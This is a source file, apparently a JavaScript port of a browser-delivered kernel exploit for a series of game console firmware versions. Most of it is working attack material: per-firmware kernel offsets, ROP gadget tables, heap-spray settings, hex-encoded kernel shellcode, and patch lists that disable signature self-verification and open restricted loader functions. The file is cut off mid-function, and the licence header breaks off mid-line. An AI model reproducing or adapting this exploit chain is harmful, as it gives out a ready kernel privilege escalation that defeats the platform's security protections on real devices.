
/*
    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.cen
    Ported from the Lua original, which ran inside a game process. This
    file runs from WebKit, where the heap is groomed by someone else and the
    page can go away mid-chain -- see the handle teardown at the bottom.
    probeAfterglow() answers whether a given process can carry the exploit
    at all; it fires nothing and patches nothing.

    What the host must provide, and raw13 does:
      sc(num, ...args)      syscall, returns {lo, hi, i32}
      bufAddr(arrayBuffer)  int64 address of the backing store
      p.read1/4/8           read in this process
      p.write1/4/8          write in this process
      p.readInto(u8, at, n)
      keepAlive             array, so our buffers 
*/

import { int64 } from "./int64.js";

const S = {
  open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, thr_self: 432,
  getpid: 20, sysctl: 202, cpuset_getaffinity: 487,
  cpuset_setaffinity: 488, dynlib_get_list: 592, dynlib_get_info: 593,
};

/* Offsets into the kernel image, one table per firmware. Everything that
   moved between 13.52 and 14.00 lives here; everything that did not is
   written once. The 13.52 column was derived from the two kernel images
   offline and cross-checked against a second method per value. */
const FIRMWARE = {
  "14.00": {
    anchor:    0x00e6c60,   /* the lock the leak hands us */
    swap_rbp:  0x0a80f68,   /* xchg rbp,rax ; ret */
    prison0:   0x111fa18,   /* holds a pointer to prison0, so read it */
    rootvnode: 0x2136e90,
    padding:   0x0b39d98,   /* start of the zero run behind kernel text */
    ghKmem:    0x0466540,
  },
  "13.52": {
    anchor:    0x00e6c60,   /* same function, same place */
    swap_rbp:  0x0a80c98,   /* 4e 95 c3, the only match in text */
    prison0:   0x111fa18,   /* same, decoded from the same instruction */
    rootvnode: 0x2136e90,
    padding:   0x0b39ad8,
    ghKmem:    0x0466290,
  },

  /* 13.00 through 13.50 are confirmed on hardware. */
  "13.00": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a803c8,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39218,
    ghKmem:    0x0465a40,
  },
  "13.02": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a803c8,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39218,
    ghKmem:    0x0465a50,
  },
  "13.04": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a803c8,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39218,
    ghKmem:    0x0465a50,
  },
  "13.50": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a80838,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39658,
    ghKmem:    0x0465e90,
  },
  "14.02": {
    anchor:    0x00e6c30,   /* -0x30 from 14.00 -- the one that moves backwards */
    swap_rbp:  0x0a81478,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b3a298,
    ghKmem:    0x0466920,
  },
  "12.00": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a80188,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b38fd8,
    ghKmem:    0x04659e0,
  },
  "12.02": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a80188,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b38fd8,
    ghKmem:    0x04659e0,
  },
  "12.50": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a80248,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39098,
    ghKmem:    0x0465a20,
  },
  "12.52": {
    anchor:    0x00e6c20,
    swap_rbp:  0x0a80248,
    prison0:   0x111fa18,
    rootvnode: 0x2136e90,
    padding:   0x0b39098,
    ghKmem:    0x0465a20,
  },
};

let K = null;

/* offsets into libSceLibcInternal, with the bytes that must be found there */
const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],   /* mov rsp,[rdi+0x38] ; pop rdi ; ret */
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],       /* mov [rdi],rax ; ret */
  load:   [0x0120b1, "488b07c3"],       /* mov rax,[rdi] ; ret */
  load8:  [0x057fae, "488b4008c3"],     /* mov rax,[rax+8] ; ret */
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

/* the read only tail of the libc text segment: executable already, claimed by
   no ELF header. An anonymous page stays non executable on this firmware
   however the mapping is widened, which is why this room is used at all. */
const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  sprays: 126,   /* a hard floor, one short of it never lands */
  object: 104,   /* sprayed object, falls into the 128 byte zone */
  window: 0x4000,
  entries: 420,
  stride: 0x90,
  seed: 45,
  spare: 8,
  batch: 60,     /* setsockopt per rop entry */
  ceiling: 63,   /* how far up to look for a free unit */
};

/* any cdev will do: the exploit only needs a file whose operation table sits
   in kernel text. Deliberately not a socket -- the spray needs all 126 of
   those, and one short of that never lands in the right bucket. */
const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

/* The bootstrap carries its kernel addresses inside the machine code, so it
   is one blob per firmware. Between 13.52 and 14.00 exactly two of its ten
   write targets moved -- the two 0x33 -> 0x37 immediates. */
const BOOTSTRAP_TABLE = {
  "14.00":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.52":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6813aa81f0037c6813da81f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.00":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6817aa71f0037c6817da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.02":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6818aa71f0037c6818da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.04":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6818aa71f0037c6818da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.50":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6819aa71f0037c6819da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "14.02":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c681daae1f0037c681ddae1f00370f"
    + "20c0480d000001000f22c031c0c3",
  "12.00":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6811aa71f0037c6811da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "12.02":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6811aa71f0037c6811da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "12.50":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6815aa71f0037c6815da71f00370f"
    + "20c0480d000001000f22c031c0c3",
  "12.52":
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6815aa71f0037c6815da71f00370f"
    + "20c0480d000001000f22c031c0c3",
};

let BOOTSTRAP = null;

/* Pick the tables for a firmware. Returns false for one we have no kernel
   stage for -- the caller must not go on, because every address below is
   then simply wrong. */
let FW_KEY = "";

function setFirmware(fw) {
  const f = FIRMWARE[fw];
  if (!f || !PATCH_TABLE[fw] || !BOOTSTRAP_TABLE[fw]) return false;
  K = f;
  PADDING = f.padding;
  PATCHES = PATCH_TABLE[fw];
  BOOTSTRAP = BOOTSTRAP_TABLE[fw];
  GH.rvaKmem = f.ghKmem;
  FW_KEY = fw;
  return true;
}

const PATCH_TABLE = {
  "14.00": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd79d, "eb",       "bzero"],
  [0x02bd7e1, "eb",       "pagezero"],
  [0x02bd85d, "eb",       "memcpy"],
  [0x02bd8a1, "eb",       "pagecopy"],
  [0x02bda4d, "eb",       "copyin"],
  [0x02bdefd, "eb",       "copyinstr"],
  [0x02bdfcd, "eb",       "copystr"],
  [0x01b7a43, "eb04",     "dlsym, first check"],
  [0x01b7a53, "eb04",     "dlsym, second check"],
  [0x01b7a73, "90e9",     "dlsym, nop and jump"],
  [0x01b7504, "90e9",     "load_prx"],
  [0x01b7ab8, "90e93c01", "dlsym, open it to every caller"],
  [0x0628684, "eb00",     "self verification"],
  [0x0628f6f, "eb00",     "delayed panic on suspend"],
  ],
  "13.52": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd4ed, "eb",       "bzero"],
  [0x02bd531, "eb",       "pagezero"],
  [0x02bd5ad, "eb",       "memcpy"],
  [0x02bd5f1, "eb",       "pagecopy"],
  [0x02bd79d, "eb",       "copyin"],
  [0x02bdc4d, "eb",       "copyinstr"],
  [0x02bdd1d, "eb",       "copystr"],
  [0x01b77a3, "eb04",     "dlsym, first check"],
  [0x01b77b3, "eb04",     "dlsym, second check"],
  [0x01b77d3, "90e9",     "dlsym, nop and jump"],
  [0x01b7264, "90e9",     "load_prx"],
  [0x01b7818, "90e93c01", "dlsym, open it to every caller"],
  [0x06283c4, "eb00",     "self verification"],
  [0x0628caf, "eb00",     "delayed panic on suspend"],
  ],
  "13.00": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd42d, "eb",        "bzero"],
  [0x02bd471, "eb",        "pagezero"],
  [0x02bd4ed, "eb",        "memcpy"],
  [0x02bd531, "eb",        "pagecopy"],
  [0x02bd6dd, "eb",        "copyin"],
  [0x02bdb8d, "eb",        "copyinstr"],
  [0x02bdc5d, "eb",        "copystr"],
  [0x01b76e3, "eb04",      "dlsym, first check"],
  [0x01b76f3, "eb04",      "dlsym, second check"],
  [0x01b7713, "90e9",      "dlsym, nop and jump"],
  [0x01b71a4, "90e9",      "load_prx"],
  [0x01b7758, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627b84, "eb00",      "self verification"],
  [0x062846f, "eb00",      "delayed panic on suspend"],
  ],
  "13.02": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd43d, "eb",        "bzero"],
  [0x02bd481, "eb",        "pagezero"],
  [0x02bd4fd, "eb",        "memcpy"],
  [0x02bd541, "eb",        "pagecopy"],
  [0x02bd6ed, "eb",        "copyin"],
  [0x02bdb9d, "eb",        "copyinstr"],
  [0x02bdc6d, "eb",        "copystr"],
  [0x01b76f3, "eb04",      "dlsym, first check"],
  [0x01b7703, "eb04",      "dlsym, second check"],
  [0x01b7723, "90e9",      "dlsym, nop and jump"],
  [0x01b71b4, "90e9",      "load_prx"],
  [0x01b7768, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627b84, "eb00",      "self verification"],
  [0x062846f, "eb00",      "delayed panic on suspend"],
  ],
  "13.04": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd43d, "eb",        "bzero"],
  [0x02bd481, "eb",        "pagezero"],
  [0x02bd4fd, "eb",        "memcpy"],
  [0x02bd541, "eb",        "pagecopy"],
  [0x02bd6ed, "eb",        "copyin"],
  [0x02bdb9d, "eb",        "copyinstr"],
  [0x02bdc6d, "eb",        "copystr"],
  [0x01b76f3, "eb04",      "dlsym, first check"],
  [0x01b7703, "eb04",      "dlsym, second check"],
  [0x01b7723, "90e9",      "dlsym, nop and jump"],
  [0x01b71b4, "90e9",      "load_prx"],
  [0x01b7768, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627b84, "eb00",      "self verification"],
  [0x062846f, "eb00",      "delayed panic on suspend"],
  ],
  "13.50": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd44d, "eb",        "bzero"],
  [0x02bd491, "eb",        "pagezero"],
  [0x02bd50d, "eb",        "memcpy"],
  [0x02bd551, "eb",        "pagecopy"],
  [0x02bd6fd, "eb",        "copyin"],
  [0x02bdbad, "eb",        "copyinstr"],
  [0x02bdc7d, "eb",        "copystr"],
  [0x01b7703, "eb04",      "dlsym, first check"],
  [0x01b7713, "eb04",      "dlsym, second check"],
  [0x01b7733, "90e9",      "dlsym, nop and jump"],
  [0x01b71c4, "90e9",      "load_prx"],
  [0x01b7778, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627fc4, "eb00",      "self verification"],
  [0x06288af, "eb00",      "delayed panic on suspend"],
  ],
  "14.02": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bda9d, "eb",        "bzero"],
  [0x02bdae1, "eb",        "pagezero"],
  [0x02bdb5d, "eb",        "memcpy"],
  [0x02bdba1, "eb",        "pagecopy"],
  [0x02bdd4d, "eb",        "copyin"],
  [0x02be1fd, "eb",        "copyinstr"],
  [0x02be2cd, "eb",        "copystr"],
  [0x01b7c63, "eb04",      "dlsym, first check"],
  [0x01b7c73, "eb04",      "dlsym, second check"],
  [0x01b7c93, "90e9",      "dlsym, nop and jump"],
  [0x01b7724, "90e9",      "load_prx"],
  [0x01b7cd8, "90e93c01",  "dlsym, open it to every caller"],
  [0x0628b04, "eb00",      "self verification"],
  [0x06293ef, "eb00",      "delayed panic on suspend"],
  ],
  "12.00": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd3cd, "eb",        "bzero"],
  [0x02bd411, "eb",        "pagezero"],
  [0x02bd48d, "eb",        "memcpy"],
  [0x02bd4d1, "eb",        "pagecopy"],
  [0x02bd67d, "eb",        "copyin"],
  [0x02bdb2d, "eb",        "copyinstr"],
  [0x02bdbfd, "eb",        "copystr"],
  [0x01b76a3, "eb04",      "dlsym, first check"],
  [0x01b76b3, "eb04",      "dlsym, second check"],
  [0x01b76d3, "90e9",      "dlsym, nop and jump"],
  [0x01b7164, "90e9",      "load_prx"],
  [0x01b7718, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627af4, "eb00",      "self verification"],
  [0x06283df, "eb00",      "delayed panic on suspend"],
  ],
  "12.02": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd3cd, "eb",        "bzero"],
  [0x02bd411, "eb",        "pagezero"],
  [0x02bd48d, "eb",        "memcpy"],
  [0x02bd4d1, "eb",        "pagecopy"],
  [0x02bd67d, "eb",        "copyin"],
  [0x02bdb2d, "eb",        "copyinstr"],
  [0x02bdbfd, "eb",        "copystr"],
  [0x01b76a3, "eb04",      "dlsym, first check"],
  [0x01b76b3, "eb04",      "dlsym, second check"],
  [0x01b76d3, "90e9",      "dlsym, nop and jump"],
  [0x01b7164, "90e9",      "load_prx"],
  [0x01b7718, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627af4, "eb00",      "self verification"],
  [0x06283df, "eb00",      "delayed panic on suspend"],
  ],
  "12.50": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd40d, "eb",        "bzero"],
  [0x02bd451, "eb",        "pagezero"],
  [0x02bd4cd, "eb",        "memcpy"],
  [0x02bd511, "eb",        "pagecopy"],
  [0x02bd6bd, "eb",        "copyin"],
  [0x02bdb6d, "eb",        "copyinstr"],
  [0x02bdc3d, "eb",        "copystr"],
  [0x01b76e3, "eb04",      "dlsym, first check"],
  [0x01b76f3, "eb04",      "dlsym, second check"],
  [0x01b7713, "90e9",      "dlsym, nop and jump"],
  [0x01b71a4, "90e9",      "load_prx"],
  [0x01b7758, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627b34, "eb00",      "self verification"],
  [0x062841f, "eb00",      "delayed panic on suspend"],
  ],
  "12.52": [
  [0x0000acd, "eb",        "bcopy"],
  [0x02bd40d, "eb",        "bzero"],
  [0x02bd451, "eb",        "pagezero"],
  [0x02bd4cd, "eb",        "memcpy"],
  [0x02bd511, "eb",        "pagecopy"],
  [0x02bd6bd, "eb",        "copyin"],
  [0x02bdb6d, "eb",        "copyinstr"],
  [0x02bdc3d, "eb",        "copystr"],
  [0x01b76e3, "eb04",      "dlsym, first check"],
  [0x01b76f3, "eb04",      "dlsym, second check"],
  [0x01b7713, "90e9",      "dlsym, nop and jump"],
  [0x01b71a4, "90e9",      "load_prx"],
  [0x01b7758, "90e93c01",  "dlsym, open it to every caller"],
  [0x0627b34, "eb00",      "self verification"],
  [0x062841f, "eb00",      "delayed panic on suspend"],
  ],
};

let PATCHES = null;

/* ------------------------------------------------------------- the host */

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

function say(fmt) { host().mark("AG", fmt); }

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }

/* The host resolves a syscall number to a libkernel stub and only ever
   scanned for its own two dozen. Ours -- open, mprotect, kqueue, kevent,
   ioctl, the dynlib pair -- are not among them, and an unresolved number
   reaches its argument marshalling as undefined. So we scan for the rest
   ourselves, with the same shape it looks for:

       48 c7 c0 <nr32>   49 89 ca   0f 05

   One pass for everything missing, not one pass per number. */
function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) 
